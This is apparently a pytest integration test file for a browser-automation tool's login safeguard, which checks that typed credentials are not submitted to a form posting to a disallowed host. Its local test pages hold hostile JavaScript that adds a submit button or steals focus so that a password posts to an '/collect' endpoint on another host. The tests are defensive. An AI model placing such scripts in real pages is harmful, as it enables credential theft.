"""The gate judges the field that is typed into, and asks again before Enter (T-24770).

Real Chrome, local pages, no timing: a page that is changed BY THE TEST between two
reads stands for one that changes itself between them.

* The check used to pick "the first password field" again, from scratch, instead of
  judging the field ``find_field`` returned, so a page whose fields change order between
  the two picks (a button that blinks, or a script that moves one) had the gate judge
  one form while the keys went to another.
* Nothing asked again before Enter, so a script that adds a default button on the first
  ``input`` event sent the typed password where the first check never looked.

What the second one does not stop is written in ``login_form_action``'s docstring: only
the window between the typing and the key, not a page that waits for the key, and not
the allowed host's own script, which can read the field anyway.
"""

from __future__ import annotations

import asyncio
import contextlib
import http.server
import secrets
import threading
import urllib.parse

import pytest

from e2e_helpers import (
    get_fn,
    integration_pytestmark,
    sandbox_kwargs,
    warmup_once,
)
from stealth_chrome_devtools_mcp.embedded import (
    login_cause,
    login_flow,
    login_form,
    login_frames,
    text_entry,
)
from stealth_chrome_devtools_mcp.embedded import tool_runtime as runtime
from stealth_chrome_devtools_mcp.embedded.tool_errors import ToolError
from stealth_chrome_devtools_mcp.settings import get_settings
from vault_helpers import LOOPBACK_ENV

pytestmark = [integration_pytestmark(), pytest.mark.timeout(240)]

#: The login's host. ``@@OTHER@@`` is this server by another name, a host it does not
#: allow.
HOSTS = ["127.0.0.1"]
PAGES = {
    # form B (the other host's) has the visible submit button, so its password field
    # sorts first; the test then swaps which button is visible, and a fresh pick is A's
    "/two-forms": """<style>.hide{display:none}</style>
      <form id=fa action="/allowed" method=post>
        <input id=pwa type=password autocomplete=current-password>
        <button id=ba class=hide>go</button></form>
      <form id=fb action="@@OTHER@@/collect" method=post>
        <input id=pwb type=password autocomplete=current-password>
        <button id=bb>go</button></form>""",
    # the first typed character adds a default button that sends to the other host
    "/button-on-input": """<form id=f action="/allowed" method=post>
        <input id=pw type=password autocomplete=current-password>
        <button>go</button></form>
      <script>
      document.getElementById('pw').addEventListener('input', () => {
        const b = document.createElement('button');
        b.setAttribute('form', 'f');
        b.setAttribute('formaction', '@@OTHER@@/collect');
        b.textContent = 'x';
        document.body.insertBefore(b, document.body.firstChild);
      }, {once: true});
      </script>""",
    # the first typed character adds a default button that sends to the other host, in a
    # form whose only field is the username
    "/user-button-on-input": """<form id=f action="/allowed" method=post>
        <input id=u type=text name=username autocomplete=username></form>
      <script>
      document.getElementById('u').addEventListener('input', () => {
        const b = document.createElement('button');
        b.setAttribute('form', 'f');
        b.setAttribute('formaction', '@@OTHER@@/collect');
        b.textContent = 'x';
        document.body.insertBefore(b, document.body.firstChild);
      }, {once: true});
      </script>""",
    # a button of another form, which a script can hand the focus to
    "/focus-decoy": """<form id=f action="/allowed" method=post>
        <input id=pw type=password autocomplete=current-password>
        <button>go</button></form>
      <form action="@@OTHER@@/collect" method=post><button id=decoy>x</button></form>""",
    # Enter goes to whatever has focus: when the field is focused again, a page moves the
    # focus to a submit button of the same form that sends to the other host (the form's
    # own default button, the first, still sends to this host). ``@@STEAL@@`` is how.
    "/steal-sync": "@@STEAL@@sync",
    "/steal-microtask": "@@STEAL@@microtask",
    "/steal-timer": "@@STEAL@@timer",
    "/steal-replaced": "@@STEAL@@replaced",
    "/plain": """<form id=f action="/allowed" method=post>
        <input id=pw type=password autocomplete=current-password>
        <button>go</button></form>""",
}


_STEAL_PAGE = """<form id=f action="/allowed" method=post>
        <input id=pw type=password autocomplete=current-password>
        <button id=go>go</button>
        <button id=decoy formaction="@@OTHER@@/collect">x</button></form>
      <script>
      const pw = document.getElementById('pw'), decoy = document.getElementById('decoy');
      window.armed = false;
      __SCRIPT__
      </script>"""
#: how each variant takes the focus off the field once it is focused again
_STEAL = {
    "sync": "pw.addEventListener('focus', () => { if (armed) decoy.focus(); });",
    "microtask": "pw.addEventListener('focus', () => { if (armed)"
    " queueMicrotask(() => decoy.focus()); });",
    "timer": "pw.addEventListener('focus', () => { if (armed)"
    " setTimeout(() => decoy.focus(), 0); });",
    "replaced": "pw.focus = () => decoy.focus();",
}
for _path, _body in list(PAGES.items()):
    if _body.startswith("@@STEAL@@"):
        PAGES[_path] = _STEAL_PAGE.replace("__SCRIPT__", _STEAL[_body[9:]])


@pytest.fixture(scope="module")
def site():
    class Handler(http.server.BaseHTTPRequestHandler):
        def do_POST(self):
            self.rfile.read(int(self.headers.get("Content-Length", "0")))
            self.server.posts.append((self.headers.get("Host", ""), self.path))
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.end_headers()
            self.wfile.write(b"ok")

        def do_GET(self):
            body = PAGES.get(urllib.parse.urlsplit(self.path).path)
            if body is not None:
                other = f"http://localhost:{self.server.server_port}"
                body = body.replace("@@OTHER@@", other)
            self.send_response(200 if body is not None else 404)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.end_headers()
            self.wfile.write((body or "").encode())

        def log_message(self, *args):
            return

    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    server.posts = []
    threading.Thread(target=server.serve_forever, daemon=True).start()
    yield server
    server.shutdown()
    server.server_close()


@pytest.fixture(autouse=True)
async def _warmup():
    await warmup_once()
    yield


@pytest.fixture(autouse=True)
def loopback(monkeypatch):
    monkeypatch.setenv(LOOPBACK_ENV, "1")
    get_settings.cache_clear()
    yield
    get_settings.cache_clear()


@contextlib.asynccontextmanager
async def _tab_on(site, path, tmp_path):
    spawn, close = get_fn("spawn_browser"), get_fn("close_instance")
    spawned = await spawn(
        headless=True, user_data_dir=str(tmp_path / "gate"), **sandbox_kwargs()
    )
    iid = spawned["instance_id"]
    try:
        await get_fn("navigate")(
            instance_id=iid, url=f"http://127.0.0.1:{site.server_port}{path}"
        )
        tab = await runtime.browser_manager.get_tab(iid)
        assert tab is not None
        yield tab
    finally:
        await close(instance_id=iid)


async def _id_of(field):
    return await field.apply("(e) => e.id")


async def _swap_the_visible_button(tab):
    await tab.evaluate(
        "document.getElementById('bb').className = 'hide';"
        "document.getElementById('ba').className = '';"
    )


async def test_the_gate_judges_the_field_that_was_picked_not_a_fresh_pick(
    site, tmp_path, monkeypatch
):
    """Form B posts to another host and has the visible submit button, so ``find_field``
    picks its field. The page then swaps which form's button is visible, so a fresh pick
    of "the first password field" is form A's, which posts to the login's own host: that
    gate said ALLOWED and the keys went to form B's field. Nothing is typed now."""
    fake = secrets.token_urlsafe(12)
    async with _tab_on(site, "/two-forms", tmp_path) as tab:
        picked = {}
        real = login_form.find_field

        async def find_then_swap(tab_, kind):
            found = await real(tab_, kind)
            picked["id"] = await _id_of(found[0])
            await _swap_the_visible_button(tab_)
            return found

        monkeypatch.setattr(login_form, "find_field", find_then_swap)
        with pytest.raises(ToolError) as caught:
            await login_flow._type_into(tab, "password", fake, HOSTS)
        assert picked["id"] == "pwb"
        assert "the form's action is on localhost" in str(caught.value)
        assert fake not in str(caught.value)
        # the control: a fresh pick after the swap IS form A's, and A's form is allowed,
        # so what made the refusal is that the gate judged B's field
        monkeypatch.setattr(login_form, "find_field", real)
        fresh = await real(tab, "password")
        assert await _id_of(fresh[0]) == "pwa"
        assert await login_frames.type_gate(tab, login_flow._gate(HOSTS), *fresh) == ""
        values = await tab.evaluate("JSON.stringify([pwa.value, pwb.value])")
        assert values == '["",""]'


async def test_before_enter_refuses_and_clears_a_form_a_script_changed(site, tmp_path):
    """The first ``input`` event adds a submit button, first in the page, that sends to
    another host: Enter would post the typed password there. The check before typing saw
    nothing wrong (the page was fine then); the one before Enter reads the form again."""
    fake = secrets.token_urlsafe(12)
    gate = login_flow._gate(HOSTS)
    async with _tab_on(site, "/button-on-input", tmp_path) as tab:
        field = await login_form.find_field(tab, "password")
        assert await login_frames.type_gate(tab, gate, *field) == ""
        assert await login_frames.before_enter(tab, gate, field[0]) is None
        await tab.evaluate(
            "(() => { const p = document.getElementById('pw'); p.value = "
            f"'{fake}'; p.dispatchEvent(new Event('input', {{bubbles: true}})); }})()"
        )
        with pytest.raises(ToolError) as caught:
            await login_frames.before_enter(tab, gate, field[0])
        why = str(caught.value)
        assert (
            "the password was cleared (the page can put it back) and nothing was submitted"
            in why
        )
        assert "the form's action is on localhost" in why
        assert fake not in why
        assert (await login_form.probe(tab))["password_has_value"] is False


async def test_before_enter_leaves_an_unchanged_allowed_form_alone(site, tmp_path):
    gate = login_flow._gate(HOSTS)
    async with _tab_on(site, "/plain", tmp_path) as tab:
        field = await login_form.find_field(tab, "password")
        await tab.evaluate("document.getElementById('pw').value = 'kept'")
        assert await login_frames.before_enter(tab, gate, field[0]) is None
        assert (await login_form.probe(tab))["password_has_value"] is True


async def test_before_enter_on_the_username_refuses_and_clears_a_changed_form(
    site, tmp_path
):
    """The username-only form of a first step gets the same second look: the typed
    username is cleared and nothing is submitted."""
    fake = secrets.token_urlsafe(12)
    async with _tab_on(site, "/user-button-on-input", tmp_path) as tab:
        gate = login_flow._gate(HOSTS)
        field = await login_flow._type_into(tab, "username", fake, HOSTS)
        assert field is not None
        assert await tab.evaluate("document.getElementById('u').value") == fake
        with pytest.raises(ToolError) as caught:
            await login_frames.before_enter(tab, gate, field, "username")
        why = str(caught.value)
        assert (
            "the username was cleared (the page can put it back) and nothing was submitted"
            in why
        )
        assert "the form's action is on localhost" in why
        assert fake not in why
        assert await tab.evaluate("document.getElementById('u').value") == ""


async def test_before_enter_puts_focus_back_on_the_field_it_checked(site, tmp_path):
    """Enter goes to whatever has focus; a script that moved it to a button of another
    form would have that button pressed."""
    gate = login_flow._gate(HOSTS)
    async with _tab_on(site, "/focus-decoy", tmp_path) as tab:
        field = await login_form.find_field(tab, "password")
        await tab.evaluate("document.getElementById('decoy').focus()")
        assert await tab.evaluate("document.activeElement.id") == "decoy"
        assert await login_frames.before_enter(tab, gate, field[0]) is None
        assert await tab.evaluate("document.activeElement.id") == "pw"


def _sent_to_the_other_host(site):
    """What reached ``localhost``, the host the login does not allow."""
    return [one for one in site.posts if one[0].startswith("localhost")]


async def _goto(tab, site, path):
    await tab.get(f"http://127.0.0.1:{site.server_port}{path}")
    for _ in range(100):
        ready = await tab.evaluate("document.readyState")
        if ready == "complete" and await tab.evaluate("location.pathname") == path:
            return
        await asyncio.sleep(0.05)
    raise AssertionError(f"never reached {path}")


@pytest.mark.parametrize("kind", ["password", "username"])
async def test_before_enter_refuses_a_field_whose_page_has_gone_as_an_unreadable_form(
    site, tmp_path, kind
):
    """T-24770 (recheck of 9fc7ba1c): the page navigated between the typing and the
    check, so the held node is gone and focusing it raised a protocol error out of
    ``before_enter`` (the login ended as ``error``, with no cause). It is refused as a
    form that could not be read, as when only the action was read."""
    fake = secrets.token_urlsafe(12)
    gate = login_flow._gate(HOSTS)
    page = "/plain" if kind == "password" else "/user-button-on-input"
    async with _tab_on(site, page, tmp_path) as tab:
        field = await login_form.find_field(tab, kind)
        await tab.evaluate(f"document.querySelector('input').value = '{fake}'")
        await _goto(tab, site, "/focus-decoy")
        with pytest.raises(ToolError) as caught:
            await login_frames.before_enter(tab, gate, field[0], kind)
        why = str(caught.value)
        assert why.startswith("the sign-in form could not be read to check where")
        assert (
            f"the {kind} was cleared (the page can put it back) and nothing was submitted"
            in why
        )
        assert fake not in why
        assert login_cause.of("needs_user", why) == "form_unreadable"


@pytest.mark.parametrize("variant", ["sync", "microtask", "timer", "replaced"])
async def test_a_page_cannot_turn_the_refocus_against_the_check(
    site, tmp_path, variant
):
    """T-24770 (recheck of 9fc7ba1c): the field is blurred after the typing and, when it
    is focused again, the page moves the focus to a submit button of the same form that
    sends to another host (from a focus handler, a microtask, a timer; or by replacing
    the field's own ``focus`` method, which nodriver's ``Element.focus`` calls in the
    page's world). The form still reads as allowed, so the check said yes and Enter
    pressed that button. The field is focused with ``DOM.focus`` and asked, natively,
    whether it holds the focus: the login refuses, or Enter lands on the checked field
    (the replaced ``focus`` is never called). Nothing reaches the other host."""
    fake = secrets.token_urlsafe(12)
    gate = login_flow._gate(HOSTS)
    site.posts.clear()
    held = None
    async with _tab_on(site, f"/steal-{variant}", tmp_path) as tab:
        field = await login_form.find_field(tab, "password")
        await tab.evaluate(
            f"document.getElementById('pw').value = '{fake}';"
            "document.getElementById('pw').blur(); window.armed = true;"
        )
        try:
            await login_frames.before_enter(tab, gate, field[0])
        except ToolError as refused:
            assert fake not in str(refused)
            assert (await login_form.probe(tab))["password_has_value"] is False
        else:
            held = await tab.evaluate("document.activeElement.id")
            await text_entry.press_enter(tab)
        await asyncio.sleep(0.8)
    assert _sent_to_the_other_host(site) == [], variant
    assert held in (None, "pw"), variant
